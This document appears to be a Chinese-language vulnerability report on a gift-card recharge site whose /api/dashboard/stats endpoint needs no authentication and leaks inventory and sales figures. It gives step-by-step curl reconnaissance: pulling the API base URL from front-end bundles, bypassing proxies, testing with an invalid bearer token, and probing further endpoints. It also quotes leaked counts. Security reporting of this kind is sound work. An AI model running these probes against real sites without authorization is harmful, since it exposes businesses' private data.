# 代充站业务后端 /api/dashboard/stats 零鉴权 → 全站兑换凭证库存与销量业务数据泄露

## 前置条件
- 业务后端可达。该类代充站常把 API 单独放在 `api.<主域>` / 独立二级域 / 独立 vhost，主站域名与 API 域不同源
- 零账号 / 零 Cookie / 零 Token / 零 Authorization（无需任何凭据）
- 浏览器 UA（Chrome/131 一类）
- curl 必须 `--noproxy '*'` 直连；本机或平台 mitm 代理会改写/缓冲响应，Cloudflare 前置时尤其容易假阴性（`cf-cache-status: DYNAMIC` 表示穿透到源站）

## 入口定位（关键前置）
后台管理系统的 API 基址通常明文写在前端 bundle 里（Vite/Vue3 构建）：
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" "https://<主站>/" -o index.html
grep -oE 'assets/[^"]+\.js' index.html | head
# 逐个下载后 grep：
grep -oE 'api\.baseURL[^,;]*|baseURL:"[^"]+"|https://[a-z0-9.-]+\.<主域>' *.js | sort -u
```
本例 bundle 内即 `const x=as("api.baseURL","https://<业务后端域>")`，同一 bundle 里还能拿到全部前端直接调用的接口路径。

## 复现步骤

### ① 主判据：零认证头读仪表板统计
```bash
AH='https://<业务后端域>'
curl -k -sS -4 --noproxy '*' -A "$UA" -D stats.hdr "$AH/api/dashboard/stats" -o stats1.json \
  -w 'CODE=%{http_code} SIZE=%{size_download}\n'
```
判据：`CODE=200` + `content-type: application/json`，body 含真实业务计数，典型字段：
`data.cards{total,available,used,disabled,processing}`、`data.gptCards`、`data.googleCards`、`data.claudeCards`、`data.bankCards`、`data.bankRechargeStats{successCount,successRate}`、`data.dailySales[{date,soldCount}]`、`data.todayStats{todayActivatedCards}`。

本例回显：cards.total=202439 / used=178687 / available=17750，gptCards.total=55024，googleCards=29158，claudeCards=199，dailySales 逐日 157→39，SIZE=10951。

### ② 活数据对照（排除静态桩 / CDN 缓存 / 单点偶发）
同一接口连发两次，比对 md5 与逐字段 diff：
```bash
curl -k -sS -4 --noproxy '*' -A "$UA" "$AH/api/dashboard/stats" -o stats2.json
md5sum stats1.json stats2.json
python3 - <<'EOF'
import json
a=json.load(open('stats1.json')); b=json.load(open('stats2.json'))
def flat(o,p=''):
    if isinstance(o,dict):
        for k,v in o.items(): yield from flat(v,p+'.'+k)
    elif isinstance(o,list):
        for i,v in enumerate(o): yield from flat(v,f'{p}[{i}]')
    else: yield p,o
da=dict(flat(a)); db=dict(flat(b))
print('diff fields:',[k for k in da if da[k]!=db.get(k)])
EOF
```
判据：差异字段仅 `.timestamp`（服务器时间）⇒ 真实活服务查询结果。本例两次 md5 不同但业务字段逐字节一致（cards.total、dailySales[0].soldCount 均相同），仅 timestamp 1794451870916→1794451878442。

### ③ 无效凭据对照（排除"鉴权头写法错误"造成的误判）
```bash
curl -k -sS -4 --noproxy '*' -A "$UA" -H 'Authorization: Bearer invalidtoken123' \
  "$AH/api/dashboard/stats" -o stats3.json
```
判据：仍 200 且业务字段与 ① 逐字段一致 ⇒ 该端点设计上完全未挂鉴权。

### ④ 第二出口（排除单端点偶发）
```bash
curl -k -sS -4 --noproxy '*' -A "$UA" "$AH/api/product-channels/active"
```
本例 200 / 669B，返回在售通道与商品配置：`[{"channelName":"（GPT兑换凭证）","channelType":"GPT_CARD","id":1,"status":1,...},{"channelName":"ChatGPT","channelType":"GOOGLE",...}]`。

### ⑤ 边界对照（证明选择性命中，不是全站无鉴权）
```bash
for p in /api/health /api/version /api/cards / /login /admin; do
  curl -k -sS -4 --noproxy '*' -A "$UA" -o /dev/null -w "$p %{http_code} %{size_download}\n" "$AH$p"
done
```
本例全部 403（`{"timestamp":"...","status":403,"error":"Forbidden","path":"/api/health"}`）⇒ 泄露是少数接口漏挂鉴权；同时证明 403 是应用层拦截，而非 Cloudflare 全站封禁。

## 证否对照（必做，避免把伪桩当漏洞）
同域 `POST /api/cards/batch-query` 用随机不存在卡号探测，若也恒返回 `found:true` / `statusText:"未使用"` / 固定 productName，则判定为伪成功桩（不查真实库），**不得计入泄露证据**。
本例 4 组随机卡号（TEST-NOT-EXIST-0001 / AAAAAAAAAAAAAAAA / ZZZZ-9999-XXXX-0000 / OW800-TEST-PROBE-2）全部 found:true、productName=Claude，createdAt 各异 → 伪桩，已排除。

## 判据汇总（命中需同时满足）
1. 零认证头 200 + 业务 JSON（库存/消耗/销量等可交叉验证的真实量级）
2. 两次采样仅服务器时间戳变化
3. 无效 Bearer 不改变结果
4. 同主机其它路径 403（选择性放行）
5. 对同域"查询"类接口单独做伪桩判定并通过

## 失败时的常见原因
- 走 mitm / 企业代理：Cloudflare 前置 + 代理改写 → 403 或空体假阴性。一律 `-k --noproxy '*'`
- 只打主站域名：API 在独立域 / 独立 vhost，必须从前端 bundle 取 baseURL
- 把 403 当"全站封禁"就放弃：主站与 API 域不同 vhost，要分别探
- 把恒真的查询桩接口（found:true）当数据泄露
- 忘带浏览器 UA：部分站按 UA 分流返回不同结果

## 影响面与定级
零鉴权可读全站兑换凭证库存与消耗全量计数、银行充值成功率、按日销量与当日激活量 —— 属经营侧业务数据。未取得单条凭证明文、用户信息或写入能力 ⇒ medium（若后续能从同源接口拿到单条凭证/用户数据，再升级）。